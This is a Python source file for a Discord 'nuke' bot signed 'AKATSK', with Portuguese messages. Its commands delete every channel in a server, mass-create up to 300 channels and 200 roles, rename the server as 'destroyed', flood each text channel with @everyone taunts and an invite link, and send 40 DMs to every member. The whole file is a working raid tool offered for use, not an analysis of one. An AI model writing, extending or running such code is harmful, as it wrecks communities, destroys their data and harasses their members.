import os
import discord
from discord.ext import commands

intents = discord.Intents.default()
intents.message_content = True
intents.guilds = True
intents.members = True

bot = commands.Bot(command_prefix="/", intents=intents)

DONOS = {
    1524210200687546459,
    1158874694385160313,
    1441114295231451166
}

SEU_ID = 1524210200687546459

@bot.event
async def on_ready():
    print(f"✅ {bot.user} está online!")

@bot.event
async def on_message(message):
    if message.author.bot:
        return
    await bot.process_commands(message)

@bot.command()
async def teste(ctx):
    await ctx.send("✅ Funcionou!")

@bot.command(name="fuderTUDO")
async def sixseven(ctx, quantidade: int):

    if quantidade < 1 or quantidade > 300:
        await ctx.send("Escolha um número entre 1 e 300.")
        return

    await ctx.send(f"🤣Fudendo tudo e criando  {quantidade}  canais novos...")

    # Apaga todos os canais
    for canal in list(ctx.guild.channels):
        try:
            await canal.delete()
        except Exception as e:
            print(f"Erro ao apagar {canal.name}: {e}")

    # Cria os novos canais
    for i in range(quantidade):
        try:
            await ctx.guild.create_text_channel(f"𝐁𝐎𝐍𝐃𝐄-𝐃𝐀-𝐀𝐊𝐀𝐓𝐒𝐊 ")
        except Exception as e:
            print(f"Erro ao criar canal: {e}")

    print("Concluído!")

@bot.command(name="fuder")
async def ego(ctx, quantidade: int):

    if quantidade < 1 or quantidade > 200:
        await ctx.send("Escolha um número entre 1 e 200.")
        return

    await ctx.send(f"🎭 Criando {quantidade} cargos...")

    for i in range(quantidade):
        try:
            await ctx.guild.create_role(name=f"SIX-SEVEN-{i+1}")
        except Exception as e:
            print(f"Erro ao criar cargo: {e}")

    await ctx.send("✅ Cargos criados com sucesso!")


@bot.command()
async def setup(ctx):
    await ctx.guild.edit(name="D̸E̸S̸T̸R̸O̸I̸D̸-B̸Y̸-A̸K̸A̸T̸S̸K̸")

    try:
        with open("/storage/emulated/0/Download/icon.png", "rb") as f:
            icon = f.read()

        await ctx.guild.edit(icon=icon)
        await ctx.send("Servidor configurado com sucesso!")

    except Exception as e:
        await ctx.send(f"Erro ao mudar ícone: {e}")
   
@bot.command(name="pernambuco")
async def criarcanais(ctx, quantidade: int):

    if quantidade < 1 or quantidade > 300:
        await ctx.send("Escolha um número entre 1 e 300.")
        return

    await ctx.send(f"📁 Criando {quantidade} canais...")

    for i in range(quantidade):
        await ctx.guild.create_text_channel(f"𝐁𝐎𝐍𝐃𝐄-𝐃𝐀-𝐀𝐊𝐀𝐓𝐒𝐊 ")

    await ctx.send("✅ Canais criados com sucesso!")

@bot.command(name="rioDeJaneiro")
async def apagar_alguns_canais(ctx, quantidade: int):

    canais = list(ctx.guild.channels)

    if quantidade < 1 or quantidade > len(canais):
        await ctx.send(f"Escolha um número entre 1 e {len(canais)}.")
        return

    await ctx.send(f"🗑️ Apagando {quantidade} canais...")

    for canal in canais[:quantidade]:
        try:
            await canal.delete()
        except Exception as e:
            print(f"Erro ao apagar {canal.name}: {e}")

    await ctx.send("✅ Canais apagados com sucesso!")                         
      
@bot.command()
async def AKT(ctx):

    guild = ctx.guild

    texto = "B̸O̸N̸D̸E̸ D̸A̸ A̸K̸A̸T̸S̸K̸ D̸O̸M̸I̸N̸A̸N̸D̸O̸ @everyone AKATSK FUDEU SEU SERVIDOR KKKKKKKKK🤣 VACILOU SEU OTARIO || AKATSK NO SERVIDOR?PODE CHORAR🤣  https://i.postimg.cc/4dnDfRB2/file-00000000059471f59fc5e2b93d193daa.png                     JOIN BOT SERVER https://discord.gg/fqs8n5Ysge"

    await ctx.send("AKATSK DOMINANDO...🤣")

    for canal in guild.text_channels:
        for i in range(20):
            try:
                await canal.send(texto)
            except:
                pass

    await ctx.send("✅ Mensagens enviadas com sucesso!")                      


@bot.command()
async def boss_AKT(ctx):

    if ctx.author.id not in DONOS:
        await ctx.send("❌ Você não tem permissão para usar este comando.")
        return

    # resto do comando aqui

    guild = ctx.guild

    texto = "B̸O̸N̸D̸E̸ D̸A̸ A̸K̸A̸T̸S̸K̸ D̸O̸M̸I̸N̸A̸N̸D̸O̸ @everyone AKATSK FUDEU SEU SERVIDOR KKKKKKKKK🤣 VACILOU SEU OTARIO || AKATSK NO SERVIDOR?PODE CHORAR🤣  AKATSK PREMIUM TA NA AREA || ADEUS A SUA PAZ🤣 || @everyone https://i.postimg.cc/4dnDfRB2/file-00000000059471f59fc5e2b93d193daa.png        JOIN BOT SERVER https://discord.gg/fqs8n5Ysge"

    await ctx.send("BOSS AKATSK DOMINANDO...🤣")

    for canal in guild.text_channels:
        for i in range(50):
            try:
                await canal.send(texto)
            except:
                pass

    await ctx.send("✅ Mensagens enviadas com sucesso!")     
@bot.command(name="ajuda")
async def ajuda(ctx):
    embed = discord.Embed(
        title="📖 Lista de Comandos",
        color=discord.Color.red()
    )

    embed.add_field(name="?teste", value="Testa se o bot está online.", inline=False)
    embed.add_field(name="?setup", value="Configura o nome e o ícone do servidor.", inline=False)
    embed.add_field(name="?fuderTUDO <quantidade>", value="Apaga todos os canais e cria novos de acordo com a quantidade colocada.", inline=False)
    embed.add_field(name="?pernambuco <quantidade>", value="Cria a quantidade de canais informada.", inline=False)
    embed.add_field(name="?rioDeJaneiro <quantidade>", value="Remove a quantidade de canais informada.", inline=False)
    embed.add_field(name="?fuder <quantidade>", value="Cria a quantidade de cargos informada.", inline=False)
    embed.add_field(name="?AKT", value="Manda uma certa quantidade de mensagens configuradas.", inline=False)
    embed.add_field(name="?boss_AKT", value="Comando exclusivo.", inline=False)
    embed.add_field(name="?ajuda", value="Mostra esta lista de comandos.", inline=False)
    embed.add_field(name="?dm todos", value="Manda mensage em DM para todos do servidor.", inline=False)

    await ctx.send(embed=embed)                                   
    
import asyncio

@bot.command()
async def dm(ctx, alvo=None):
    mensagem = "BONDE DA AKATSK NA AREA!!! @everyone"

    if alvo == "todos":
        enviados = 0

        for membro in ctx.guild.members:
            if not membro.bot:
                try:
                    for i in range(40):
                        await membro.send(mensagem)

                    enviados += 1
                    await asyncio.sleep(1)

                except:
                    pass

        await ctx.send(f"✅ DM enviada para {enviados} membros.")

    else:
        await ctx.send("❌ Use: `?dm todos`")                                                                                                                                                             
import os

bot.run(os.getenv("DISCORD_TOKEN"))